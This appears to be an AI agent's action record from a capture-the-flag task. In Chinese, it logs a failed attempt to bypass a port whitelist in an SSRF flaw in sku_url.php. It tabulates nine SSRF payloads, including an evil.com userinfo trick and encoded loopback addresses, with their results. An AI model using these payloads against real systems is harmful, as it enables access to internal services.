# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 端口绕过全路径证伪，落档否定证据

## Params

```json
{"@action":"output_evidence","evidence":"## SSRF端口绕过探测结论\n\n**目标端点**: sku_url.php POST url参数\n\n**测试payload与结果**:\n\n| # | Payload | 结果 | 判定 |\n|---|---------|------|------|\n| 1 | http://127.0.0.1:4455@evil.com | Invalid port | 被拒，parse_url正确解析host=evil.com无端口 |\n| 2 | http://2130706433:4455/ | Connection refused | 端口检查通过但PHP无法解析十进制IP |\n| 3 | http://0x7f000001:4455/ | Connection refused | 同上，十六进制IP不被PHP stream wrapper支持 |\n| 4 | http://127.0.0.1:04455/ | 200/1140B 文档页 | 端口检查通过，PHP解析04455为整数4455，正常到达4455服务 |\n| 5 | http://[::1]:4455/ | Connection refused | 服务未监听IPv6 |\n| 6 | http://127.1:4455/ | Connection refused | PHP不解析短IP |\n| 7 | http://localhost:4455/ | 200/1139B 文档页 | 通过，localhost解析到127.0.0.1 |\n| 8 | http://172.18.0.2:4455/ | 200/1140B 文档页 | 通过，skumodel容器的Docker网络IP |\n| 9 | http://172.18.0.1:4455/ | Connection refused | Docker网关无4455服务 |\n\n**关键发现**:\n- 端口白名单仅校验port==4455，不校验host\n- 所有通过检查的变体仍连接到4455端口的同一服务\n- 无任何技术能绕过端口限制到达其他端口\n- file://、gopher://、dict://协议在端口检查阶段即被拦截\n\n**结论**: 假设「SSRF端口绕过可达其他端口/协议」证伪。sku_url.php的SSRF能力被严格限制为对127.0.0.1:4455(或等价地址)的HTTP GET请求，该服务已在1-2-4中完全枚举且无flag读取能力。","human_readable_thought":"端口绕过全路径证伪，落档否定证据","identifier":"ssrf_port_bypass_conclusion","next_movements":[{"id":"ssrf_port_bypass_probe","op":"done"}]}
```

